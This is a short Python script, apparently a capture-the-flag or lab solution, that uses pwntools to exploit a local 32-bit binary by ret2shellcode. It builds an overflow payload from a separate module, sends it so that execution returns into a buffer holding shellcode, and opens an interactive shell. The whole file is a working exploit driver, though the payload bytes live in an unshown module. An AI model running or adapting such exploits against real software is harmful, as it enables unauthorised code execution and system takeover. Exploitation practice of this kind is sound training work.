#!/usr/bin/env python3
"""ret2shellcode: copy 25-byte shellcode into buf2, then return to buf2."""
from pathlib import Path

from pwn import *

import payloads


def main() -> None:
    context.log_level = "info"
    context.arch = "i386"
    target = Path(__file__).resolve().parent.parent / payloads.RET2SHELLCODE_TARGET
    payload = payloads.build_ret2shellcode()
    log.info("target=%s payload=%d bytes shellcode=%d bytes", target, len(payload), len(payloads.SHELLCODE))
    log.info("shellcode=%s", payloads.SHELLCODE.hex())
    log.info("return address -> buf2 %#x", payloads.RET2SHELLCODE_BUF2)
    sh = process([str(target)])
    sh.sendline(payload)
    sh.interactive()


if __name__ == "__main__":
    main()
